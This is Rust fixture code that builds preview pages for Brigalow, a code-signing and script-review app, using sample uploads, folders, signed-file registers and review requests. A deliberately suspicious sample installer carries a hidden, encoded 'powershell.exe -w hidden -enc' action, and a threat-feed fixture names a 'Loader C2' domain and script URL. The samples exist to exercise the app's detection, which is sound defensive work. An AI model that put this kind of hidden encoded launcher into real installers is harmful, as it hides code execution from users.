    use brigalow_crypto::program::{
        self,
        sample::{Installer, Program},
    };
    let file = if name.ends_with(".exe") {
        Program {
            text: "https://labels.example.gov.au/api",
            administrator: true,
            ..Default::default()
        }
        .build()
    } else if kind == Sample::Blocked {
        Installer {
            maker: "Unknown",
            actions: vec![(
                "SetUpPrinter",
                0x0c00 | 34,
                "SystemFolder",
                "powershell.exe -w hidden -enc SQBFAFgA",
            )],
            files: vec![("helper.exe", 90_112)],
            ..Default::default()
        }
        .build()
    } else {
        Installer {
            maker: "Department of Examples",
            actions: vec![
                (
                    "RegisterAgent",
                    0x0c00 | 34,
                    "INSTALLFOLDER",
                    "ExampleAgent.exe --register",
                ),
                ("CheckSpace", 6, "SpaceScript", ""),
            ],
            binaries: vec![("SpaceScript", "Set files = CreateObject(\"Scripting.FileSystemObject\")\r\nIf files.GetDrive(\"C\").FreeSpace < 500000000 Then\r\n    MsgBox \"This needs 500 MB of space.\"\r\nEnd If\r\n")],
            services: vec!["ExampleAgent"],
            registry: vec![(2, "Software\\Department of Examples\\Tools", "InstallPath", "[INSTALLFOLDER]")],
            files: vec![
                ("ExampleAgent.exe", 1_204_224),
                ("ExampleTools.exe", 2_867_200),
                ("Read me.txt", 2_104),
            ],
            cabinet: "#tools.cab",
        }
        .build()
    };
    let (mut listed, _) = sample(kind);
    listed.intake.name = name.into();
    listed.intake.size = file.len();
    listed.intake.origin = Some(if kind == Sample::Blocked {
        "Downloaded from the printer supplier\u{2019}s website: https://printers.example/downloads"
            .into()
    } else {
        "Built by the Tools team from version 2.1 in our own source control: https://builds.example.gov.au/tools/482".into()
    });
    let mut listing = program::inspect(name, &file).unwrap();
    let found = std::mem::take(&mut listing.findings);
    if let Some(report) = listed.intake.report.as_mut() {
        report.detonation.completed = false;
        let verdict = report.verdict(Uuid::nil(), name, DIGEST, WithoutReview::Plain);
        listed.intake.verdict = Some(verdict.unwrap().with(found));
        let (all, _) =
            brigalow_core::intel::observables(&brigalow_core::programs::links(&listing.text));
        listed.intake.compared = Some(Compared {
            mentions: all.len(),
            shown: all
                .into_iter()
                .map(|o| Mentioned {
                    value: o.value,
                    line: o.line,
                })
                .collect(),
            ..compared(false)
        });
    } else {
        listing = Default::default();
    }
    let shell = if viewer == "sam" {
        developer("scripts")
    } else {
        shell("scripts")
    };
    let reading = Reading::program(listing);
    view(
        shell,
        &person(viewer),
        NOW,
        &listed,
        &reading,
        1,
        &people(viewer),
    )
}
fn compared(found: bool) -> Compared {
    let mentions = |value: &str| Mentioned {
        value: value.into(),
        line: Some(2),
    };
    Compared {
        lists: vec![ListUsed {
            name: "Example CERT".into(),
            entries: 48_213,
            updated: Some(NOW - 900),
        }],
        mentions: if found { 2 } else { 0 },
        shown: if found {
            vec![
                mentions("updates.example.com"),
                mentions("https://updates.example.com/steps.ps1"),
            ]
        } else {
            vec![]
        },
        matches: if found {
            vec![Match {
                feed: "Example CERT".into(),
                indicator: "indicator--1".into(),
                name: "Loader C2".into(),
                kind: Kind::Domain,
                listed: "updates.example.com".into(),
                found: "updates.example.com".into(),
                line: Some(2),
            }]
        } else {
            vec![]
        },
    }
}
/// What the list holds for this person: Sam sees only their own uploads.
fn rows(viewer: &str) -> Vec<Row> {
    EVERY[..8]
        .iter()
        .map(|kind| sample(*kind).0)
        .filter(|l| viewer != "sam" || l.intake.principal.actor == "sam")
        .map(|l| Row::new(&l, &person(viewer), NOW, &people(viewer)))
        .collect()
}
fn list(viewer: &str, show: Show, rows: Vec<Row>) -> ListTemplate {
    let busy = rows.iter().any(|r| r.status.busy);
    let (rows, filters) = filter(rows, show);
    ListTemplate {
        shell: if viewer == "sam" {
            developer("scripts")
        } else {
            shell("scripts")
        },
        can_upload: true,
        no_key: None,
        all: viewer != "sam",
        latest_only: false,
        projects: vec![(Uuid::from_u128(2), "Internal scripts".into())],
        show: filters.iter().find(|f| f.current).unwrap().name,
        filters,
        search: String::new(),
        takes: Takes::default(),
        accept: choices(Takes::default(), None).1,
        only: None,
        busy,
        rows,
        errors: vec![],
        said: Said::default(),
        accepted: 0,
        endings: vec![],
        max_files: 20,
    }
}
/// A folder of old scripts, as its owner or a reviewer sees it.
/// Signed files that a version from before 1.102 checked.
fn older_check(files: usize, waiting: usize) -> crate::again::Older {
    let names = [
        "Month end/Start-Close.ps1",
        "Updates/Install-Updates.ps1",
        "Updates/Run-All.ps1",
    ];
    let names = names.iter().take(files).enumerate();
    crate::again::Older {
        files: names
            .map(|(i, n)| (Uuid::from_u128(11 + i as u128), n.to_string()))
            .collect(),
        gone: 0,
        waiting,
        failed: None,
        old_sandbox: false,
        can_ask: true,
        link: "/check-again".into(),
    }
}
fn folder(viewer: &str, kinds: &[Sample], show: &str) -> folders::FolderTemplate {
    folder_with(viewer, kinds, show, false)
}
fn folder_with(
    viewer: &str,
    kinds: &[Sample],
    show: &str,
    all_key_off: bool,
) -> folders::FolderTemplate {
    let signed = [
        "Month end/Get-LargeFiles.ps1",
        "Month end/Archive/Get-LargeFiles.ps1",
        "Print servers/Restart-PrintSpooler.ps1",
        "Profiles/Remove-StaleProfiles.ps1",
        "Updates/Install-Updates.ps1",
        "Updates/Old/Get-Status.ps1",
    ];
    let mut files: Vec<_> = kinds
        .iter()
        .zip(signed)
        .map(|(kind, path)| FolderFile {
            path: path.into(),
            file: Ok(sample(*kind).0),
            settled: true,
        })
        .collect();
    // One of them runs another, which was rejected.
    if let ([Sample::Approved, Sample::Rejected, ..], Ok(first)) = (kinds, &mut files[0].file) {
        let verdict = first.intake.verdict.as_mut().unwrap();
        verdict.reasons.push(Finding {
            rule: "can-change-things".into(),
            severity: Severity::Medium,
            detail: "Runs another file, \"$PSScriptRoot\\Archive\\Get-LargeFiles.ps1\". It isn't part of this one, so it can change after this is approved".into(),
            line: Some(4),
        });
    }
    let takes = Takes {
        macros: true,
        ..Default::default()
    };
    let [database, script] =
        ["Stock.accdb", "inventory.vbs"].map(|name| crate::intake::refusal(name, takes).unwrap());
    let old = "Brigalow can\u{2019}t sign macros in .xls files. In Office, use Save As to save it as .xlsm, then upload that.";
    for (path, why) in [
        ("Budget/Forecast.xls", old),
        ("Stock/Stock.accdb", &database),
        ("Vendor/inventory.vbs", &script),
        (
            "Vendor/Setup.ps1",
            "It already has a signature. Check in Windows that it\u{2019}s one you trust.",
        ),
    ] {
        files.push(FolderFile {
            path: path.into(),
            file: Err(why.into()),
            settled: false,
        });
    }
    let states: Vec<_> = kinds.iter().map(|k| sample(*k).0).collect();
    let count = |names: &[&str]| {
        let mine = states.iter().filter(|l| names.contains(&outcome::state(l)));
        mine.count() as i64
    };
    let counts = Counts {
        files: files.len() as i64,
        busy: count(&["scanning", "signing"]),
        review: count(&["awaiting_approval"]),
        blocked_since: 0,
        signed: count(&["signed"]),
        stopped: count(&["blocked", "rejected", "expired", "failed"]),
        left_out: 4,
    };
    let project = (Uuid::from_u128(2), "Internal scripts".to_string());
    let about = Folder {
        id: Uuid::from_u128(21),
        project: project.0,
        owner: "sam".into(),
        name: "Finance scripts".into(),
        reference: Some("CHG0031337".into()),
        created_at: NOW - 86400,
        added_at: Some(NOW - 80000),
        expected: counts.files as i32,
        sent_at: Some(NOW - 79000),
        counts,
    };
    let (shell, chooser) = match viewer {
        "sam" => (
            developer("scripts"),
            Some(folders::Chooser::new(
                Some((about.id, about.name.clone())),
                vec![project],
                Takes::default(),
            )),
        ),
        _ => (shell("scripts"), None),
    };
    let key_off: std::collections::HashSet<Uuid> = match all_key_off {
        true => files
            .iter()
            .filter_map(|f| f.file.as_ref().ok().map(|l| l.intake.id))
            .collect(),
        false => Default::default(),
    };
    let viewed = (about, files);
    folders::view(
        shell,
        &person(viewer),
        NOW,
        viewed,
        &people(viewer),
        (show, 1),
        chooser,
        &key_off,
    )
}
fn folder_list(viewer: &str, takes: Takes) -> folders::IndexTemplate {
    let row = |name: &str, counts: [i64; 5]| folders::FolderRow {
        id: Uuid::from_u128(21),
        name: name.into(),
        who: match viewer {
            "sam" => "You",
            // As long as a real one, because short names hid a squashed column.
            _ if name.starts_with("Login") => {
                "Sign scripts in Contoso/login-scripts on Azure DevOps"
            }
            _ => "Sam Riley",
        }
        .into(),
        when: When(NOW - 86400),
        counts: Counts {
            files: counts.iter().sum(),
            blocked_since: 0,
            signed: counts[0],
            review: counts[1],
            busy: counts[2],
            stopped: counts[3],
            left_out: counts[4],
        },
    };
    folders::IndexTemplate {
        shell: match viewer {
            "sam" => developer("scripts"),
            _ => shell("scripts"),
        },
        chooser: (viewer == "sam").then(|| {
            let project = (Uuid::from_u128(2), "Internal scripts".into());
            folders::Chooser::new(None, vec![project], takes)
        }),
        no_key: None,
        all: viewer != "sam",
        folders: vec![
            row("Finance scripts", [212, 34, 18, 7, 11]),
            row("Login scripts", [41, 0, 0, 2, 0]),
        ],
    }
}
fn overview(viewer: &str) -> HomeTemplate {
    HomeTemplate {
        shell: if viewer == "sam" {
            developer("overview")
        } else {
            shell("overview")
        },
        request_id: Uuid::nil(),
        can_manage: viewer != "sam",
        no_projects: false,
        setup_next: None,
        halt: None,
        unready: vec![],
        ending_keys: 0,
        uploads: Some(Summary {
            all: viewer != "sam",
            recent: rows(viewer).into_iter().take(5).collect(),
        }),
        daily: Default::default(),
        old_list: None,
        ending_tokens: 0,
        clocks_apart: None,
        own_due: Default::default(),
        overdue: 0,
    }
}
/// Three projects that can't sign yet: one without anything, one without a policy, and an ID that isn't a project.
fn unready() -> Vec<crate::manage::MissingIn> {
    let one = |project, policies: &[&str], needs_key| crate::intake::Unready {
        project: Uuid::from_u128(project),
        policies: policies.iter().map(|p| p.to_string()).collect(),
        needs_key,
        nothing: needs_key,
    };
    let names = [
        (Uuid::from_u128(31), "Finance".to_string()),
        (Uuid::from_u128(32), "Payroll".to_string()),
    ];
    let all = [
        one(31, &["finance-auto", "finance-review"], true),
        one(32, &["payroll-review"], false),
        one(33, &["lab-auto", "lab-review"], true),
    ];
    crate::manage::missing_in(&all, &names)
}
/// What people who look after keys see when a key that uploads need doesn't sign.
fn halt(keys: &[(u128, crate::intake::Stops)]) -> Option<crate::intake::Halt> {
    let waits = keys.iter().all(|(_, why)| why.waits());
    let keys = keys.iter().map(|(id, why)| {
        let id = Uuid::from_u128(id << 96 | id);
        crate::intake::HaltedKey {
            id,
            short: crate::manage::short_id(id),
            why: *why,
        }
    });
    Some(crate::intake::Halt {
        heading: match waits {
            true => "Files have to wait before they\u{2019}re signed",
            false => "Nothing can be signed right now",
        },
        waits,
        keys: keys.collect(),
        lists: "http://pki.example.gov.au/issuing-ca.crl".into(),
    })
}
/// A certificate came back from an authority that this server doesn't know, or without its issuing one.
fn stranger() -> KeyRecord {
    let mut key = signing_key(106, KeyState::Certified, Purpose::Intake);
    (key.trust, key.anchor) = (TrustTier::Untrusted, None);
    key.chain = vec![crate::manage::tests::cert_der(
        NOW - 86_400,
        NOW + 300 * 86_400,
    )];
    key
}
fn custodian(at: &'static str) -> Shell {
    Shell {
        name: Some("Cam Lee".into()),
        role: "Key custodian".into(),
        can_manage_users: false,
        teams: false,
        limited: false,
        to_admit: 0,
        can_audit: false,
        ..administrator(at)
    }
}
fn keys_page(
    shell: Shell,
    keys: &[KeyRecord],
    said: &crate::revocation::Said,
) -> crate::manage::KeysTemplate {
    let mut page = crate::manage::keys_view(
        shell,
        keys,
        &[(Uuid::from_u128(2), "Internal scripts".into())],
        None,
        &Default::default(),
        said,
        true,
        NOW,
        Default::default(),
        None,
    );
    page.backend_id = "hsm-sydney".into();
    page
}
fn waiting(name: &str, who: &str, who_can: Option<&str>) -> Pending {
    Pending {
        href: "/orgs/x/scripts/y".into(),
        name: name.into(),
        who: who.into(),
        closes: Some(When(NOW + 86400 * 7 - 3600)),
        who_can: who_can.map(Into::into),
        files: None,
        key_off: false,
        before: None,
        ticket: None,
        again: None,
        open_by: None,
    }
}
fn settled(name: &str, kind: Sample) -> Settled {
    let progress = sample(kind).0.request.unwrap();
    let rejected = outcome::by_a_person(&progress);
    Settled {
        href: "/orgs/x/scripts/y".into(),
        name: name.into(),
        who: "Sam Riley".into(),
        label: if rejected { "Rejected" } else { "Signed" },
        tone: if rejected { "bad" } else { "ok" },
        note: outcome::settled(&progress.state, &progress, &people("alex")),
        at: progress.closed_at.map(When),
    }
}
fn request(is_script: bool, rejected: bool) -> RequestTemplate<'static> {
    let entry = |who: &str, approved: bool, reason: Option<&str>| Entry {
        who: who.into(),
        label: if approved { "Approved" } else { "Rejected" },
        tone: if approved { "ok" } else { "bad" },
        at: When(NOW - 600),
        reason: reason.map(Into::into),
    };
    let mut decisions = vec![entry("Jo Nguyen (jo.nguyen@example.gov.au)", true, None)];
    if rejected {
        decisions.push(entry("You", false, Some(REASON)));
    }
    let progress = sample(Sample::Rejected).0.request.unwrap();
    RequestTemplate {
        shell: Shell {
            lab: rejected,
            ..shell("requests")
        },
        id: Uuid::from_u128(11),
        is_script,
        artifact: if is_script {
            "Restart-PrintSpooler.ps1"
        } else {
            "agent-2.4.1-x64-installer.msi"
        },
        requester: if is_script {
            "Sam Riley (sam.riley@example.gov.au)".into()
        } else {
            "example-org/tools on GitHub".into()
        },
        digest: DIGEST.into(),
        status: if rejected { "Rejected" } else { "Needs review" },
        tone: if rejected { "bad" } else { "warn" },
        policy_name: "release-windows",
        key_id: Uuid::from_u128(11).to_string(),
        algorithm: "RSA-3072",
        trust: "Self-hosted trust",
        claims: crate::approvals::came_from(
            &[
                ("environment", "production"),
                ("iss", "https://token.actions.githubusercontent.com"),
                ("ref", "refs/heads/main"),
                ("repository", "example-org/tools"),
                ("run_id", "20418833907"),
                ("sha", "4f1d2c7a9b3e5d6f8a0b1c2d3e4f5a6b7c8d9e0f"),
                ("sub", "repo:example-org/tools:environment:production"),
                ("workflow", "Release"),
            ]
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .into(),
        ),
        metadata: vec![("ticket", "CHG0031337"), ("version", "2.4.1")],
        outcome: rejected
            .then(|| outcome::request(&progress, "sam", &people("alex")))
            .flatten(),
        decisions,
        approval_summary: "Needs 2 of 3 named reviewers. One rejection stops it.".into(),
        closes: (!rejected).then_some(When(NOW + 86400 * 7 - 3600)),
        gates: vec![
            ("malware".into(), "Not run yet".into()),
            ("rebuild".into(), "Not run yet".into()),
        ],
        can_decide: !rejected,
        key_off: false,
        asked_again: false,
        from_a_build: true,
        token_by: None,
        changed_mind: false,
        can_withdraw: false,
        why_not: None,
    }
}
fn pages() -> Vec<(&'static str, String)> {
    let id = Uuid::from_u128(11);
    let render = |r: Result<String, askama::Error>| r.unwrap();
    vec![
        ("overview", render(overview("alex").render())),
        ("overview-developer", render(overview("sam").render())),
        (
            "overview-without-scripts",
            render(
                HomeTemplate {
                    shell: Shell {
                        scripts: false,
                        can_upload: false,
                        to_review: 0,
                        ..shell("overview")
                    },
                    can_manage: false,
                    uploads: None,
                    ..overview("alex")
                }
                .render(),
            ),
        ),
        (
            "overview-alerts",
            render(
                HomeTemplate {
                    shell: Shell {
                        scripts: false,
                        can_upload: false,
                        to_review: 0,
                        to_admit: 0,
                        expiring_keys: 2,
                        email_failing: true,
                        webhooks_late: Some((12, late())),
                        threat_problems: 1,
                        ..administrator("overview")
                    },
                    ending_keys: 2,
                    can_manage: false,
                    uploads: None,
                    daily: brigalow_store::intake::Daily {
                        slow: vec![(Uuid::from_u128(1), "Setup 4.2.msi".into())],
                        unfinished: (1..=7)
                            .map(|n| (Uuid::from_u128(n), format!("Get-Report-{n:02}.ps1")))
                            .collect(),
                        waiting: vec![
                            (Uuid::from_u128(1), "Restart-PrintSpooler.ps1".into()),
                            (Uuid::from_u128(2), "Get-DiskReport.ps1".into()),
                        ],
                        closing: 2,
                        windows_down: true,
                    },
                    old_list: Some(12),
                    ending_tokens: 1,
                    clocks_apart: Some("74 minutes".into()),
                    ..overview("alex")
                }
                .render(),
            ),
        ),
        (
            "scripts",
            render(list("sam", Show::All, rows("sam")).render()),
        ),
        (
            "scripts-all",
            render(list("alex", Show::All, rows("alex")).render()),
        ),
        (
            "scripts-stopped",
            render(list("sam", Show::Stopped, rows("sam")).render()),
        ),
        (
            "scripts-empty",
            render(list("sam", Show::All, vec![]).render()),
        ),
        (
            "scripts-errors",
            render(
                ListTemplate {
                    errors: vec![
                        (
                            "report.exe".into(),
                            "Only PowerShell files (.ps1, .psm1 or .psd1) can be signed.".into(),
                        ),
                        (
                            "legacy.ps1".into(),
                            "Save the script as UTF-8 with BOM.".into(),
                        ),
                    ],
                    said: Said::new(Some("CHG0031337"), None),
                    accepted: 1,
                    ..list("sam", Show::All, rows("sam"))
                }
                .render(),
            ),
        ),
        (
            "scripts-line-endings",
            render(
                ListTemplate {
                    endings: vec!["Get-LargeFiles.ps1".into(), "Restart-IIS.ps1".into()],
                    ..list("sam", Show::All, rows("sam"))
                }
                .render(),
            ),
        ),
        ("signed-files-no-such-print", {
            let mut page = crate::register::sample(administrator("scripts"), vec![], "all");
            (page.total, page.older) = (0, None);
            page.search = "4C7F".repeat(16);
            page.carry = format!("q={}", page.search);
            render(page.render())
        }),
        ("signed-files-dates", {
            let mut page = crate::register::sample(administrator("scripts"), vec![], "no");
            (page.total, page.older) = (0, None);
            (page.from, page.to) = ("2026-12-01".into(), "2026-12-31".into());
            page.search = "Sam".into();
            page.carry = "from=2026-12-01&to=2026-12-31&q=Sam".into();
            page.dates = Some(("1 December 2026 to 31 December 2026".into(), "q=Sam".into()));
            render(page.render())
        }),
        ("signed-files-moved", {
            let mut page = crate::register::sample(administrator("scripts"), vec![], "all");
            (page.total, page.older) = (0, None);
            page.search = "4c7f".repeat(16);
            page.carry = format!("q={}", page.search);
            page.moved = page.looked;
            let html = render(page.render());
            assert!(html.contains("Or it\u{2019}s missing from this copy of the database."));
            html
        }),
        ("signed-files", {
            let entry = |n: u128, name: &str, by: Option<&str>, who: &str| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(When(NOW - 5_000 * n as i64)),
                approved_by: by.map(Into::into),
                who: who.into(),
                build: None,
                reference: None,
                deleted: false,
                since: None,
                later: None,
                owner: None,
                due: None,
            };
            let entries = vec![
                entry(1, "Get-LargeFiles.ps1", None, "Sam Riley"),
                crate::register::Entry {
                    reference: Some("CHG0031337".into()),
                    ..entry(2, "Restart-PrintSpooler.ps1", Some("You"), "Sam Riley")
                },
                crate::register::Entry {
                    path: Some("Month end/Archive/Get-Status.ps1".into()),
                    source: Some((Uuid::from_u128(70), "tools, build 20261223.4".into())),
                    ..entry(3, "Get-Status.ps1", None, "Jo Nguyen")
                },
                crate::register::Entry {
                    since: Some(crate::intake::Status {
                        label: "Needs a reviewer",
                        tone: "warn",
                        busy: false,
                    }),
                    ..entry(4, "Get-ShareReport.ps1", None, "Sam Riley")
                },
                crate::register::Entry {
                    later: Some("You read it later".into()),
                    ..entry(5, "Get-OldFiles.ps1", None, "Jo Nguyen")
                },
                entry(6, "Budget 2027.xlsm", Some("Jo Nguyen, Priya Shah"), "Sam Riley"),
                crate::register::Entry {
                    build: crate::builds::in_brief(&pipeline(GITHUB)),
                    ..entry(8, "Set-Proxy.ps1", Some("You"), "example-org/tools on GitHub")
                },
                crate::register::Entry {
                    deleted: true,
                    since: Some(crate::intake::NOW_BLOCKED),
                    ..entry(7, "ToolSetup.msi", Some("Priya Shah"), "Jo Nguyen")
                },
            ];
            let shell = Shell {
                to_read: 1,
                now_blocked: 1,
                ..shell("scripts")
            };
            render(crate::register::sample(shell, entries, "all").render())
        }),
        ("signed-hand-over", {
            let entry = |n: u128, name: &str, who: &str| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(When(NOW - 31_000_000 - 90_000 * n as i64)),
                approved_by: None,
                who: who.into(),
                build: None,
                reference: None,
                deleted: false,
                since: None,
                later: None,
                owner: None,
                due: None,
            };
            let entries = vec![
                entry(1, "Get-LargeFiles.ps1", "Sam Riley"),
                crate::register::Entry {
                    owner: Some("Owner: Alex Chen".into()),
                    due: Some((When(NOW + 600_000), false)),
                    ..entry(2, "Restart-PrintSpooler.ps1", "Sam Riley")
                },
                crate::register::Entry {
                    owner: Some("No owner".into()),
                    due: Some((When(NOW - 600_000), true)),
                    build: crate::builds::in_brief(&pipeline(GITHUB)),
                    ..entry(3, "Set-Proxy.ps1", "example-org/tools on GitHub")
                },
            ];
            let mut page = crate::register::sample(administrator("scripts"), entries, "all");
            (page.choosing, page.heirs) = (true, heirs());
            page.carry = "choose=true".into();
            (page.total, page.older) = (3, None);
            page.person = Some((crate::auth::hash("sam"), "Sam Riley".into()));
            let html = render(page.render());
            assert!(html.contains("Files that Sam Riley looks after"));
            assert!(html.contains("name=\"file\"") && html.contains("Overdue") && html.contains("Stop choosing"));
            html
        }),
        ("signed-overdue", {
            let entry = |n: u128, name: &str| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(When(NOW - 32_000_000)),
                approved_by: Some("Alex Chen".into()),
                who: "You".into(),
                build: None,
                reference: None,
                deleted: n == 2,
                since: None,
                later: None,
                owner: None,
                due: Some((When(NOW - 86_400 * n as i64), true)),
            };
            let entries = vec![entry(1, "Get-LargeFiles.ps1"), entry(2, "Get-Status.ps1")];
            let mut page = crate::register::sample(developer("scripts"), entries, "overdue");
            (page.all, page.total, page.older) = (false, 2, None);
            page.owner = "me".into();
            page.carry = "owner=me".into();
            let html = render(page.render());
            assert!(html.contains("say whether it\u{2019}s still needed"));
            assert!(html.contains("Nothing is stopped by itself."));
            html
        }),
        ("signed-same-code", {
            let entry = |n: u128, name: &str, who: &str, stopped: bool| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(When(NOW - 500_000 * n as i64)),
                approved_by: Some("Alex Chen".into()),
                who: who.into(),
                build: None,
                reference: Some(format!("CHG003133{n}")),
                deleted: false,
                since: stopped.then_some(crate::intake::NOW_BLOCKED),
                later: None,
                owner: None,
                due: None,
            };
            let entries = vec![
                entry(1, "Clear-OldLogs.ps1", "Jo Nguyen", false),
                entry(2, "Clean-Temp.ps1", "Sam Riley", true),
            ];
            let mut page = crate::register::sample(administrator("scripts"), entries, "all");
            page.code = Some(crate::intake::SameCode {
                id: Uuid::from_u128(7),
                name: "Clean-Temp.ps1".into(),
                files: vec![],
                cut: false,
                lines: String::new(),
                refused: None,
            });
            page.carry = "code=00000000-0000-0000-0000-000000000007".into();
            (page.total, page.older) = (2, None);
            render(page.render())
        }),
        ("signed-same-lines", {
            let entry = |n: u128, name: &str, who: &str| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(crate::outcome::When(NOW - 86_400)),
                approved_by: Some("Alex Chen".into()),
                who: who.into(),
                build: None,
                reference: None,
                deleted: false,
                since: None,
                later: None,
                owner: None,
                due: None,
            };
            let entries = vec![
                entry(1, "Clear-OldLogs.ps1", "Jo Nguyen"),
                entry(3, "New-Starter.ps1", "Lee Park"),
            ];
            let mut page = crate::register::sample(administrator("scripts"), entries, "all");
            page.code = Some(crate::intake::SameCode {
                id: Uuid::from_u128(7),
                name: "Clean-Temp.ps1".into(),
                files: vec![],
                cut: false,
                lines: "4".into(),
                refused: None,
            });
            page.carry = "code=00000000-0000-0000-0000-000000000007&lines=4".into();
            (page.total, page.older) = (2, None);
            render(page.render())
        }),
        ("signed-not-looked", {
            let mut page = crate::register::sample(administrator("scripts"), vec![], "all");
            page.code = Some(crate::intake::SameCode {
                id: Uuid::from_u128(7),
                name: "Clean-Temp.ps1".into(),
                files: vec![],
                cut: false,
                lines: "400".into(),
                refused: Some("unreadable"),
            });
            page.carry = "code=00000000-0000-0000-0000-000000000007&lines=400".into();
            (page.total, page.older) = (0, None);
            render(page.render())
        }),
        ("signed-blocked", {
            let entry = |n: u128, name: &str, by: Option<&str>| crate::register::Entry {
                id: Uuid::from_u128(n),
                name: name.into(),
                path: None,
                source: None,
                signed: Some(When(NOW - 90_000 * n as i64)),
                approved_by: by.map(Into::into),
                who: "Sam Riley".into(),
                build: None,
                reference: None,
                deleted: false,
                since: Some(crate::intake::NOW_BLOCKED),
                later: None,
                owner: None,
                due: None,
            };
            let entries = vec![entry(1, "Restart-IIS.ps1", Some("Jo Nguyen")), entry(2, "ToolSetup.exe", Some("Alex Chen"))];
            let mut page = crate::register::sample(administrator("scripts"), entries, "blocked");
            (page.total, page.older) = (2, None);
            render(page.render())
        }),
        ("scripts-latest", {
            let page = list("alex", Show::All, rows("alex"));
            render(ListTemplate { latest_only: true, ..page }.render())
        }),
        ("folders", render(folder_list("sam", Takes::default()).render())),
        ("folders-no-key", {
            let mut page = folder_list("sam", Takes::default());
            page.no_key = Some(NO_KEY);
            render(page.render())
        }),
        ("scripts-no-key", {
            let mut page = list("sam", Show::All, rows("sam"));
            page.no_key = Some(NO_KEY);
            render(page.render())
        }),
        ("scripts-program-key-off", {
            let mut page = list("sam", Show::All, rows("sam"));
            page.takes.programs = true;
            page.no_key = Some(crate::intake::NoKey {
                heading: "Programs can\u{2019}t be signed right now".into(),
                then: crate::intake::WAIT_WITH_THOSE,
                ..NO_KEY
            });
            render(page.render())
        }),
        ("folders-with-macros", render(folder_list("sam", MACROS).render())),
        ("folders-all", render(folder_list("alex", MACROS).render())),
        (
            "folder",
            render(folder("sam", &EVERY[..6], "all").render()),
        ),
        (
            "folder-review",
            render(folder("alex", &[Sample::Signed, Sample::Waiting, Sample::Waiting], "review").render()),
        ),
        (
            "folder-finished",
            render(folder("sam", &[Sample::Signed, Sample::Signed, Sample::Approved], "all").render()),
        ),
        (
            "folder-unmet",
            render(folder("sam", &[Sample::Approved, Sample::Rejected, Sample::Signed], "all").render()),
        ),
        (
            "folder-stopped",
            render({
                let mut page = folder("sam", &EVERY[..6], "all");
                (page.expected, page.stopped_early, page.counts.busy) = (120, true, 0);
                page.render()
            }),
        ),
        (
            "folder-no-key",
            render({
                let mut page = folder("sam", &EVERY[..6], "all");
                page.no_key = Some(NO_KEY);
                page.render()
            }),
        ),
        (
            "folder-key-off",
            render(
                folder_with("alex", &[Sample::Signed, Sample::Approved, Sample::Waiting], "all", true)
                    .render(),
            ),
        ),
        (
            "folder-sending",
            render({
                let mut page = folder("sam", &EVERY[..6], "all");
                (page.expected, page.sending) = (120, true);
                page.render()
            }),
        ),
        (
            "script-from-folder-decided",
            render({
                let mut page = script(Sample::Approved, "alex");
                page.folder = Some(Source {
                    folder: Uuid::from_u128(21),
                    name: "Finance scripts".into(),
                    path: "Updates/Old/Get-Status.ps1".into(),
                    created_at: NOW - 86400,
                });
                (page.decided, page.can_download) = (true, false);
                page.next = Some(Uuid::from_u128(12));
                page.render()
            }),
        ),
        (
            "script-needs-another",
            render({
                let mut page = script(Sample::Approved, "sam");
                let why = "Loads Updates/Old/Common.psm1, which isn\u{2019}t signed (rejected)";
                page.need = Some((true, why.into()));
                page.render()
            }),
        ),
        (
            "folder-left-out",
            render(folder("sam", &[Sample::Signed], "left_out").render()),
        ),
        (
            "script-from-folder",
            render({
                let mut page = script(Sample::Waiting, "alex");
                page.folder = Some(Source {
                    folder: Uuid::from_u128(21),
                    name: "Finance scripts".into(),
                    path: "Print servers/Restart-PrintSpooler.ps1".into(),
                    created_at: NOW - 86400,
                });
                page.render()
            }),
        ),
        (
            "script-line-endings",
            render(unix(Sample::Checking, "alex").render()),
        ),
        (
            "script-line-endings-rejected",
            render(unix(Sample::Rejected, "sam").render()),
        ),
        (
            "script-line-endings-signed",
            render(unix(Sample::Signed, "sam").render()),
        ),
        (
            "script-checking",
            render(script(Sample::Checking, "alex").render()),
        ),
        (
            "script-review",
            render(script(Sample::Waiting, "alex").render()),
        ),
        ("script-review-windows", {
            let mut page = script(Sample::Waiting, "alex");
            page.windows = Some(brigalow_core::intake::OnWindows {
                completed: true,
                timed_out: false,
                exit_code: Some(0),
                events: vec![],
                commands: vec![
                    "Restart-Service -Name Spooler -WhatIf False (error: Cannot find any service with service name 'Spooler'.)".into(),
                    "Get-Date -Format o".into(),
                    "Write-Output".into(),
                ],
                tried: vec!["Get-Date".into(), "Write-Output".into()],
                system: "Windows Server 2022 Datacenter, build 20348.6019".into(),
            });
            render(page.render())
        }),
        ("script-news-reader", render(later(Concern::Unread, "alex", None, None).render())),
        ("script-news-author", render(later(Concern::Unread, "sam", None, None).render())),
        ("script-news-read", render(later(Concern::Unread, "sam", Some("alex"), None).render())),
        ("script-news-own", render(later(Concern::Unread, "alex", Some("alex"), None).render())),
        ("script-news-stopped", render(later(Concern::Unread, "sam", Some("alex"), Some("It reads the payroll share. Nobody outside Finance should run it.")).render())),
        ("script-can-stop", {
            let mut page = script(Sample::Approved, "alex");
            page.can_stop = true;
            page.same_code = true;
            render(page.render())
        }),
        ("script-news-harmful", render(later(Concern::Harmful, "sam", None, None).render())),
        ("script-again-unfinished", {
            let mut page = script(Sample::Signed, "sam");
            page.steps[1].again = Some((When(NOW - 3600), false));
            render(page.render())
        }),
        ("script-review-password", render(with_password("alex").render())),
        ("script-password-author", render(with_password("sam").render())),
        // Nothing risky was found, but this organisation has a person read everything.
        ("script-review-by-choice", {
            let (mut listed, _) = sample(Sample::Waiting);
            let (clean, content) = sample(Sample::Signed);
            listed.intake.name = clean.intake.name;
            listed.intake.reference = None;
            if let Some(report) = &listed.intake.report {
                let verdict = report.verdict(Uuid::nil(), "a.ps1", DIGEST, WithoutReview::Nothing);
                listed.intake.verdict = verdict.ok();
            }
            render(shown(&listed, &content, "sam").render())
        }),
        ("script-review-changes", {
            let (listed, content) = sample(Sample::Waiting);
            let mut page = shown(&listed, &content, "alex");
            let old = content.replace("-WhatIf:$WhatIf", "").replace("param([switch]$WhatIf)\r\n", "");
